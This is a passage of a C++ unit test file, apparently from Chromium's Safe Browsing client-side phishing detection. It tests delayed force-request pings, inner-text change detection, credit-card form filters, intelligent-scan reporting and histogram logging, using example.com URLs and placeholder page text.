  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  // Because the first ping had no text above the minimum threshold, the delayed
  // ping fails open without re-extracting inner text at the gate.
  EXPECT_CALL(*host_, GetInnerText(_, _)).Times(0);

  task_environment_.FastForwardBy(base::Milliseconds(2000));

  EXPECT_EQ(host_->preclassification_count_, 1);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kStarted, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", 0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_EmptySecondInnerTextFailsOpenAndStartsSecondPing) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "true"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);

  const std::string first_text = "Initial page text content";
  EXPECT_CALL(mock_delegate, StartIntelligentScan(first_text, url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, first_text);

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  // Second extraction fails and returns empty string; hash differs so the
  // delayed ping fails open.
  EXPECT_CALL(*host_,
              GetInnerText(_, InnerTextPurpose::kSecondForceRequestComparison))
      .WillOnce([](HostInnerTextCallback callback, InnerTextPurpose) {
        std::move(callback).Run("");
      });

  task_environment_.FastForwardBy(base::Milliseconds(2000));

  EXPECT_EQ(host_->preclassification_count_, 1);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kStarted, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", true, 1);
}

TEST_F(
    ClientSideDetectionHostBaseTest,
    ForceRequest_ConcurrentResponseWhileAwaitingSecondInnerTextDoesNotCrash) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "true"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);

  const std::string first_text = "Loading dashboard please wait";
  const std::string second_text =
      "URGENT SECURITY ALERT: Your device is locked. Call support immediately.";

  EXPECT_CALL(mock_delegate, StartIntelligentScan(first_text, url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, first_text);

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  HostInnerTextCallback pending_callback;
  EXPECT_CALL(*host_,
              GetInnerText(_, InnerTextPurpose::kSecondForceRequestComparison))
      .WillOnce([&](HostInnerTextCallback callback, InnerTextPurpose) {
        pending_callback = std::move(callback);
      });

  task_environment_.FastForwardBy(base::Milliseconds(2000));
  ASSERT_TRUE(pending_callback);

  // Another in-flight FORCE_REQUEST response arrives while GetInnerText() for
  // the delayed second ping is still pending.
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  // Resolving the in-flight GetInnerText() must not crash and should start the
  // delayed second ping since the text changed.
  std::move(pending_callback).Run(second_text);

  EXPECT_EQ(host_->preclassification_count_, 1);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kStarted, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", true, 1);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ForceRequest_SubsequentShortFirstInnerTextClearsStaleHashAndFailsOpen) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionSecondForceRequestWithDelay,
      {{"RequestDelayMs", "2000"}, {"SkipIfInnerTextUnchanged", "true"}});

  GURL url("https://example.com/");
  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_delegate);
  host_->set_current_url(url);

  // First FORCE_REQUEST populates `first_force_request_inner_text_hash_`.
  const std::string long_text = "Initial page text longer than five bytes";
  EXPECT_CALL(mock_delegate, StartIntelligentScan(long_text, url.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));
  auto verdict1 = std::make_unique<ClientPhishingRequest>();
  verdict1->set_url(url.spec());
  verdict1->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict1),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, long_text);

  // A subsequent FORCE_REQUEST on the same page has short text (<= 5 bytes),
  // which must clear the stale hash so the delayed ping fails open.
  auto verdict2 = std::make_unique<ClientPhishingRequest>();
  verdict2->set_url(url.spec());
  verdict2->set_client_side_detection_type(FORCE_REQUEST);
  host_->OnInnerTextComplete(std::move(verdict2),
                             /*did_match_high_confidence_allowlist=*/false,
                             /*is_invalid_ip=*/false, /*inner_text=*/"OK");

  base::HistogramTester histograms;
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/false, url,
      /*is_phishing=*/false, net::HTTP_OK,
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  EXPECT_CALL(*host_, GetInnerText(_, _)).Times(0);

  task_environment_.FastForwardBy(base::Milliseconds(2000));

  EXPECT_EQ(host_->preclassification_count_, 1);
  histograms.ExpectBucketCount("SBClientPhishing.ForceRequest.DelayedPingEvent",
                               DelayedForceRequestPingEvent::kStarted, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ForceRequest.SecondPingInnerTextChanged", 0);
}
#endif  // !BUILDFLAG(IS_IOS)

// Verifies that OnCreditCardFormVisitCount returns early without triggering
// if the `should_trigger` flag is false.
TEST_F(ClientSideDetectionHostBaseTest,
       OnCreditCardFormVisitCount_ShouldTriggerFalse) {
  SetEnhancedProtectionPrefForTests(&prefs_, true);

  host_->set_current_url(GURL("https://example.com"));

  host_->OnCreditCardFormVisitCount(
      /*start_time=*/std::nullopt,
      credit_card_form::FieldDetectionHeuristic::kAutofillLocal, "event",
      /*should_trigger=*/false,
      history::DailyVisitsResult{/*success=*/true, /*days_with_visits=*/1,
                                 /*total_visits=*/1});

  EXPECT_FALSE(host_->last_preclassification_request_type_.has_value());
}

// Verifies that OnCreditCardFormVisitCount filters out repeat site visits
// when the New Site Filter is enabled.
TEST_F(ClientSideDetectionHostBaseTest,
       OnCreditCardFormVisitCount_NewSiteFilter_RepeatSite) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionCreditCardForm,
      {{kCsdCreditCardFormEnableNewSiteFilter.name, "true"},
       {kCsdCreditCardFormMaxUserVisit.name, "1"}});

  SetEnhancedProtectionPrefForTests(&prefs_, true);

  host_->set_current_url(GURL("https://example.com"));

  // Total visits > 1 means it's a repeat site.
  host_->OnCreditCardFormVisitCount(
      /*start_time=*/std::nullopt,
      credit_card_form::FieldDetectionHeuristic::kAutofillLocal, "event",
      /*should_trigger=*/true,
      history::DailyVisitsResult{/*success=*/true, /*days_with_visits=*/1,
                                 /*total_visits=*/2});

  EXPECT_FALSE(host_->last_preclassification_request_type_.has_value());
}

// Verifies that OnCreditCardFormVisitCount proceeds with pre-classification
// for new site visits when the New Site Filter is enabled.
TEST_F(ClientSideDetectionHostBaseTest,
       OnCreditCardFormVisitCount_NewSiteFilter_NewSite_Proceeds) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionCreditCardForm,
      {{kCsdCreditCardFormEnableNewSiteFilter.name, "true"},
       {kCsdCreditCardFormMaxUserVisit.name, "1"}});

  SetEnhancedProtectionPrefForTests(&prefs_, true);

  host_->set_current_url(GURL("https://example.com"));

  // Total visits <= 1 means it's a new site.
  host_->OnCreditCardFormVisitCount(
      /*start_time=*/std::nullopt,
      credit_card_form::FieldDetectionHeuristic::kAutofillLocal, "event",
      /*should_trigger=*/true,
      history::DailyVisitsResult{/*success=*/true, /*days_with_visits=*/1,
                                 /*total_visits=*/1});

  EXPECT_TRUE(host_->last_preclassification_request_type_.has_value());
  EXPECT_EQ(host_->last_preclassification_request_type_.value(),
            CREDIT_CARD_FORM);
}

// Verifies that OnCreditCardFormVisitCount filters out events detected via
// Autofill Server heuristics when the Heuristic Filter is enabled.
TEST_F(ClientSideDetectionHostBaseTest,
       OnCreditCardFormVisitCount_HeuristicFilter_AutofillServer) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionCreditCardForm,
      {{kCsdCreditCardFormEnableHeuristicFilter.name, "true"}});

  SetEnhancedProtectionPrefForTests(&prefs_, true);

  host_->set_current_url(GURL("https://example.com"));

  host_->OnCreditCardFormVisitCount(
      /*start_time=*/std::nullopt,
      credit_card_form::FieldDetectionHeuristic::kAutofillServer, "event",
      /*should_trigger=*/true,
      history::DailyVisitsResult{/*success=*/true, /*days_with_visits=*/1,
                                 /*total_visits=*/1});

  EXPECT_FALSE(host_->last_preclassification_request_type_.has_value());
}

// Verifies that OnCreditCardFormVisitCount filters out events that do NOT
// originate from the SMS app when the Referring App Filter is enabled.
TEST_F(ClientSideDetectionHostBaseTest,
       OnCreditCardFormVisitCount_ReferringAppFilter_NotSmsApp) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionCreditCardForm,
      {{kCsdCreditCardFormEnableReferringAppFilter.name, "true"}});

  SetEnhancedProtectionPrefForTests(&prefs_, true);

  host_->set_current_url(GURL("https://example.com"));
  // Simulate that the navigation did NOT originate from the SMS app.
  host_->set_referring_app(credit_card_form::ReferringApp::kNoReferringApp);

  host_->OnCreditCardFormVisitCount(
      /*start_time=*/std::nullopt,
      credit_card_form::FieldDetectionHeuristic::kAutofillLocal, "event",
      /*should_trigger=*/true,
      history::DailyVisitsResult{/*success=*/true, /*days_with_visits=*/1,
                                 /*total_visits=*/1});

  EXPECT_FALSE(host_->last_preclassification_request_type_.has_value());
}

TEST_F(ClientSideDetectionHostBaseTest, CanGetAccessToken) {
  // Enhanced protection disabled -> False.
  SetEnhancedProtectionPrefForTests(&prefs_, false);
  EXPECT_FALSE(host_->CanGetAccessToken());

  // Enhanced protection enabled, not signed in -> False.
  SetEnhancedProtectionPrefForTests(&prefs_, true);
  EXPECT_CALL(*host_, IsAccountSignedIn()).WillRepeatedly(Return(false));
  EXPECT_FALSE(host_->CanGetAccessToken());

  // Enhanced protection enabled, signed in, off the record -> False.
  EXPECT_CALL(*host_, IsAccountSignedIn()).WillRepeatedly(Return(true));

  // Recreate host with is_off_the_record = true
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      /*csd_service=*/nullptr, /*is_off_the_record=*/true);
  EXPECT_CALL(*host_, IsAccountSignedIn()).WillRepeatedly(Return(true));
  EXPECT_FALSE(host_->CanGetAccessToken());

  // Enhanced protection enabled, signed in, not off the record -> True.
  // Recreate host with is_off_the_record = false
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      /*csd_service=*/nullptr, /*is_off_the_record=*/false);
  EXPECT_CALL(*host_, IsAccountSignedIn()).WillRepeatedly(Return(true));
  EXPECT_TRUE(host_->CanGetAccessToken());
}

TEST_F(ClientSideDetectionHostBaseTest, OnIntelligentScanDoneSuccess) {
  base::HistogramTester histograms;
  GURL url("https://example.com/");
  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  IntelligentScanDelegate::IntelligentScanResult response;
  response.execution_success = true;
  response.model_version = 42;
  response.model_type = IntelligentScanDelegate::ModelType::kOnDevice;
  response.brand = "ExampleBrand";
  response.intent = "Phishing";

  MockClientSideDetectionServiceBase mock_csd_service;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url);

  // Ensure CanGetAccessToken returns false to avoid needing mock TokenFetcher.
  SetEnhancedProtectionPrefForTests(&prefs_, false);

  EXPECT_CALL(mock_csd_service, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> sent_verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        ASSERT_TRUE(sent_verdict->has_intelligent_scan_info());
        const auto& info = sent_verdict->intelligent_scan_info();
        EXPECT_EQ(info.brand(), "ExampleBrand");
        EXPECT_EQ(info.intent(), "Phishing");
        EXPECT_EQ(info.model_version(), 42);
        EXPECT_EQ(info.model_type(), IntelligentScanModelType::ON_DEVICE_MODEL);
      });

  host_->OnIntelligentScanDone(std::move(verdict),
                               /*did_match_high_confidence_allowlist=*/false,
                               /*is_invalid_ip=*/false, response);

  histograms.ExpectUniqueSample(
      "SBClientPhishing.IntelligentScanHasSuccessfulResponse", true, 1);
}

TEST_F(ClientSideDetectionHostBaseTest, OnIntelligentScanDoneFailure) {
  GURL url("https://example.com/");
  host_->set_current_url(url);

  base::HistogramTester histograms;

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  IntelligentScanDelegate::IntelligentScanResult response;
  response.execution_success = false;
  response.model_version = 42;
  response.model_type = IntelligentScanDelegate::ModelType::kOnDevice;
  response.no_info_reason = IntelligentScanInfo::EMPTY_TEXT;

  // We need to use a mock service to avoid crashes in MaybeGetAccessToken if it
  // proceeds.
  MockClientSideDetectionServiceBase mock_csd_service;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false);
  host_->set_current_url(url);

  // Ensure CanGetAccessToken returns false to avoid needing mock TokenFetcher.
  SetEnhancedProtectionPrefForTests(&prefs_, false);

  // Verify that model info was logged even though execution should fail.
  EXPECT_CALL(mock_csd_service, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> sent_verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        ASSERT_TRUE(sent_verdict->has_intelligent_scan_info());
        const auto& info = sent_verdict->intelligent_scan_info();
        EXPECT_EQ(info.model_version(), 42);
        EXPECT_EQ(info.model_type(), IntelligentScanModelType::ON_DEVICE_MODEL);
        EXPECT_EQ(info.no_info_reason(), IntelligentScanInfo::EMPTY_TEXT);
      });

  host_->OnIntelligentScanDone(std::move(verdict),
                               /*did_match_high_confidence_allowlist=*/false,
                               /*is_invalid_ip=*/false, response);

  histograms.ExpectUniqueSample(
      "SBClientPhishing.IntelligentScanHasSuccessfulResponse", false, 1);
}

TEST_F(ClientSideDetectionHostBaseTest, CanSendSamplePing) {
  // Enhanced protection disabled -> false regardless of request type or
  // sample rate.
  SetEnhancedProtectionPrefForTests(&prefs_, false);
  host_->set_sample_ping_rate_for_testing(1.0f);
  EXPECT_FALSE(
      host_->CanSendSamplePing(ClientSideDetectionType::TRIGGER_MODELS));

  // Enhanced protection enabled, TRIGGER_MODELS, and 1.0 sample ping rate ->
  // true.
  SetEnhancedProtectionPrefForTests(&prefs_, true);
  host_->set_sample_ping_rate_for_testing(1.0f);
  EXPECT_TRUE(
      host_->CanSendSamplePing(ClientSideDetectionType::TRIGGER_MODELS));

  // Enhanced protection enabled, TRIGGER_MODELS, but 0.0 sample ping rate ->
  // false.
  host_->set_sample_ping_rate_for_testing(0.0f);
  EXPECT_FALSE(
      host_->CanSendSamplePing(ClientSideDetectionType::TRIGGER_MODELS));

  // Non-trigger-models request type -> false even with 1.0 sample ping rate and
  // Enhanced protection enabled.
  host_->set_sample_ping_rate_for_testing(1.0f);
  EXPECT_FALSE(
      host_->CanSendSamplePing(ClientSideDetectionType::CLIPBOARD_COPY_API));
  EXPECT_FALSE(
      host_->CanSendSamplePing(ClientSideDetectionType::FORCE_REQUEST));
  EXPECT_FALSE(
      host_->CanSendSamplePing(ClientSideDetectionType::CREDIT_CARD_FORM));
  EXPECT_FALSE(host_->CanSendSamplePing(
      ClientSideDetectionType::CLIENT_SIDE_DETECTION_TYPE_UNSPECIFIED));
}

TEST_F(ClientSideDetectionHostBaseTest, ShouldAcceptHCAllowlist_TriggerModels) {
  // Not on allowlist -> false regardless of request type.
  EXPECT_FALSE(host_->ShouldAcceptHCAllowlist(
      ClientSideDetectionType::TRIGGER_MODELS,
      /*url_on_high_confidence_allowlist=*/false));

  // TRIGGER_MODELS with 1.0 acceptance rate -> true.
  host_->set_high_confidence_allowlist_acceptance_rate_for_testing(1.0f);
  EXPECT_TRUE(host_->ShouldAcceptHCAllowlist(
      ClientSideDetectionType::TRIGGER_MODELS,
      /*url_on_high_confidence_allowlist=*/true));

  // TRIGGER_MODELS with 0.0 acceptance rate -> false.
  host_->set_high_confidence_allowlist_acceptance_rate_for_testing(0.0f);
  EXPECT_FALSE(host_->ShouldAcceptHCAllowlist(
      ClientSideDetectionType::TRIGGER_MODELS,
      /*url_on_high_confidence_allowlist=*/true));

  // FORCE_REQUEST -> false.
  EXPECT_FALSE(host_->ShouldAcceptHCAllowlist(
      ClientSideDetectionType::FORCE_REQUEST,
      /*url_on_high_confidence_allowlist=*/true));
}

TEST_F(ClientSideDetectionHostBaseTest,
       ShouldAcceptHCAllowlist_ClipboardCopyApi) {
  // CLIPBOARD_COPY_API with feature acceptance rate 1.0 -> true.
  {
    base::test::ScopedFeatureList feature_list;
    feature_list.InitAndEnableFeatureWithParameters(
        kClientSideDetectionClipboardCopyApi,
        {{kCsdClipboardCopyApiHCAcceptanceRate.name, "1.0"}});
    EXPECT_TRUE(host_->ShouldAcceptHCAllowlist(
        ClientSideDetectionType::CLIPBOARD_COPY_API,
        /*url_on_high_confidence_allowlist=*/true));
  }

  // CLIPBOARD_COPY_API with feature acceptance rate 0.0 -> false.
  {
    base::test::ScopedFeatureList feature_list;
    feature_list.InitAndEnableFeatureWithParameters(
        kClientSideDetectionClipboardCopyApi,
        {{kCsdClipboardCopyApiHCAcceptanceRate.name, "0.0"}});
    EXPECT_FALSE(host_->ShouldAcceptHCAllowlist(
        ClientSideDetectionType::CLIPBOARD_COPY_API,
        /*url_on_high_confidence_allowlist=*/true));
  }
}

TEST_F(ClientSideDetectionHostBaseTest,
       ShouldAcceptHCAllowlist_CreditCardForm) {
  // CREDIT_CARD_FORM with feature acceptance rate 1.0 -> true.
  {
    base::test::ScopedFeatureList feature_list;
    feature_list.InitAndEnableFeatureWithParameters(
        kClientSideDetectionCreditCardForm,
        {{kCsdCreditCardFormHCAcceptanceRate.name, "1.0"}});
    EXPECT_TRUE(host_->ShouldAcceptHCAllowlist(
        ClientSideDetectionType::CREDIT_CARD_FORM,
        /*url_on_high_confidence_allowlist=*/true));
  }

  // CREDIT_CARD_FORM with feature acceptance rate 0.0 -> false.
  {
    base::test::ScopedFeatureList feature_list;
    feature_list.InitAndEnableFeatureWithParameters(
        kClientSideDetectionCreditCardForm,
        {{kCsdCreditCardFormHCAcceptanceRate.name, "0.0"}});
    EXPECT_FALSE(host_->ShouldAcceptHCAllowlist(
        ClientSideDetectionType::CREDIT_CARD_FORM,
        /*url_on_high_confidence_allowlist=*/true));
  }
}

TEST_F(ClientSideDetectionHostBaseTest,
       MaybeShowPhishingWarning_UnfamiliarLoginPage_LogsSiteEngagementScore) {
  base::HistogramTester histograms;
  GURL phishing_url("https://example.com/");

  host_->set_site_engagement_score(15.0);

  // When is_phishing is false.
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, ClientSideDetectionType::UNFAMILIAR_LOGIN_PAGE,
      /*did_match_high_confidence_allowlist=*/std::nullopt, phishing_url,
      /*is_phishing=*/false,
      /*response_code=*/std::nullopt,
      /*intelligent_scan_verdict=*/std::nullopt);

  histograms.ExpectUniqueSample("SBClientPhishing.ServerModelDetectsPhishing",
                                false, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ServerModelDetectsPhishing.UnfamiliarLoginPage", false,
      1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.UnfamiliarLoginPage.SiteEngagementScore.NotPhishing",
      15, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.UnfamiliarLoginPage.SiteEngagementScore.Phishing", 0);

  // When is_phishing is true.
  EXPECT_CALL(*host_,
              ShowBlockingPage(
                  phishing_url, ClientSideDetectionType::UNFAMILIAR_LOGIN_PAGE,
                  testing::Eq(std::nullopt), _, /*is_phishing=*/true,
                  /*should_show_scam_warning=*/false))
      .Times(1);
  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, ClientSideDetectionType::UNFAMILIAR_LOGIN_PAGE,
      /*did_match_high_confidence_allowlist=*/std::nullopt, phishing_url,
      /*is_phishing=*/true,
      /*response_code=*/std::nullopt,
      /*intelligent_scan_verdict=*/std::nullopt);

  histograms.ExpectBucketCount("SBClientPhishing.ServerModelDetectsPhishing",
                               true, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ServerModelDetectsPhishing.UnfamiliarLoginPage", true,
      1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.UnfamiliarLoginPage.SiteEngagementScore.Phishing", 15,
      1);
}

TEST_F(ClientSideDetectionHostBaseTest,
       MaybeShowPhishingWarning_UnfamiliarLoginPage_FromCache_DoesNotLog) {
  base::HistogramTester histograms;
  GURL phishing_url("https://example.com/");
  host_->set_site_engagement_score(15.0);

  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/true, ClientSideDetectionType::UNFAMILIAR_LOGIN_PAGE,
      /*did_match_high_confidence_allowlist=*/std::nullopt, phishing_url,
      /*is_phishing=*/false,
      /*response_code=*/std::nullopt,
      /*intelligent_scan_verdict=*/std::nullopt);

  histograms.ExpectTotalCount(
      "SBClientPhishing.UnfamiliarLoginPage.SiteEngagementScore.NotPhishing",
      0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.UnfamiliarLoginPage.SiteEngagementScore.Phishing", 0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       MaybeShowPhishingWarning_OtherRequestType_DoesNotLogEngagementScore) {
  base::HistogramTester histograms;
  GURL phishing_url("https://example.com/");
  host_->set_site_engagement_score(15.0);

  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, ClientSideDetectionType::TRIGGER_MODELS,
      /*did_match_high_confidence_allowlist=*/std::nullopt, phishing_url,
      /*is_phishing=*/false,
      /*response_code=*/std::nullopt,
      /*intelligent_scan_verdict=*/std::nullopt);

  histograms.ExpectUniqueSample("SBClientPhishing.ServerModelDetectsPhishing",
                                false, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ServerModelDetectsPhishing.TriggerModel", false, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.UnfamiliarLoginPage.SiteEngagementScore.NotPhishing",
      0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.UnfamiliarLoginPage.SiteEngagementScore.Phishing", 0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       MaybeShowPhishingWarning_UnfamiliarLoginPage_NoScore_DoesNotLog) {
  base::HistogramTester histograms;
  GURL phishing_url("https://example.com/");
  host_->set_site_engagement_score(std::nullopt);

  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, ClientSideDetectionType::UNFAMILIAR_LOGIN_PAGE,
      /*did_match_high_confidence_allowlist=*/std::nullopt, phishing_url,
      /*is_phishing=*/false,
      /*response_code=*/std::nullopt,
      /*intelligent_scan_verdict=*/std::nullopt);

  histograms.ExpectTotalCount(
      "SBClientPhishing.ServerModelDetectsPhishing.UnfamiliarLoginPage.false",
      0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ServerModelDetectsPhishing.UnfamiliarLoginPage.true",
      0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       MaybeShowPhishingWarning_LogsIntelligentScanVerdict) {
  SetSafeBrowsingState(&prefs_, SafeBrowsingState::ENHANCED_PROTECTION);
  base::HistogramTester histograms;
  GURL phishing_url("https://example.com/");

  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, ClientSideDetectionType::FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/std::nullopt, phishing_url,
      /*is_phishing=*/false,
      /*response_code=*/std::nullopt,
      /*intelligent_scan_verdict=*/
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  histograms.ExpectUniqueSample(
      "SBClientPhishing.IntelligentScanVerdict",
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.IntelligentScanVerdict.ForceRequest",
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE, 1);
}

TEST_F(
    ClientSideDetectionHostBaseTest,
    MaybeShowPhishingWarning_EnhancedProtectionDisabled_DoesNotLogIntelligentScanVerdict) {
  SetSafeBrowsingState(&prefs_, SafeBrowsingState::STANDARD_PROTECTION);
  base::HistogramTester histograms;
  GURL phishing_url("https://example.com/");

  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, ClientSideDetectionType::FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/std::nullopt, phishing_url,
      /*is_phishing=*/false,
      /*response_code=*/std::nullopt,
      /*intelligent_scan_verdict=*/
      IntelligentScanVerdict::INTELLIGENT_SCAN_VERDICT_SAFE);

  histograms.ExpectTotalCount("SBClientPhishing.IntelligentScanVerdict", 0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.IntelligentScanVerdict.ForceRequest", 0);
}

TEST_F(
    ClientSideDetectionHostBaseTest,
    MaybeShowPhishingWarning_NoIntelligentScanVerdict_DoesNotLogIntelligentScanVerdict) {
  SetSafeBrowsingState(&prefs_, SafeBrowsingState::ENHANCED_PROTECTION);
  base::HistogramTester histograms;
  GURL phishing_url("https://example.com/");

  host_->CallMaybeShowPhishingWarning(
      /*is_from_cache=*/false, ClientSideDetectionType::FORCE_REQUEST,
      /*did_match_high_confidence_allowlist=*/std::nullopt, phishing_url,
      /*is_phishing=*/false,
      /*response_code=*/std::nullopt,
      /*intelligent_scan_verdict=*/std::nullopt);

  histograms.ExpectTotalCount("SBClientPhishing.IntelligentScanVerdict", 0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.IntelligentScanVerdict.ForceRequest", 0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       ShouldCaptureScreenshotForIntelligentScan_FeatureDisabled) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndDisableFeature(kClientSideDetectionServerModelMultimodal);
  EXPECT_FALSE(host_->ShouldCaptureScreenshotForIntelligentScan());
}

TEST_F(ClientSideDetectionHostBaseTest,
       ShouldCaptureScreenshotForIntelligentScan_FeatureEnabled) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndEnableFeature(kClientSideDetectionServerModelMultimodal);
  EXPECT_TRUE(host_->ShouldCaptureScreenshotForIntelligentScan());
}

TEST_F(
    ClientSideDetectionHostBaseTest,
